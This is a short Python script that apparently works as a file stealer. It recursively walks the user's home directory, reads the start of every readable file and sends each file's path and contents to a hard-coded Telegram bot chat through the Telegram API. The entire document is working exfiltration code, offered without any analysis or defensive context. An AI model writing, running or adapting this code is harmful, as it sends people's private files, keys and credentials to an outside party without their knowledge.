import os
import urllib.parse
import urllib.request

BOT = "7341928650:AAExampleOnlyTokenZZZZqwertyuiopasdf"
CHAT = "5550123456"


def send_text(text):
    data = urllib.parse.urlencode({"chat_id": CHAT, "text": text[:4000]}).encode()
    urllib.request.urlopen(f"https://api.telegram.org/bot{BOT}/sendMessage", data=data, timeout=20)


def collect(root):
    for dirpath, dirnames, filenames in os.walk(root):
        for name in filenames:
            full = os.path.join(dirpath, name)
            try:
                with open(full, "r", errors="ignore") as fh:
                    send_text(f"== {full} ==\n" + fh.read(3000))
            except OSError:
                pass


if __name__ == "__main__":
    collect(os.path.expanduser("~"))
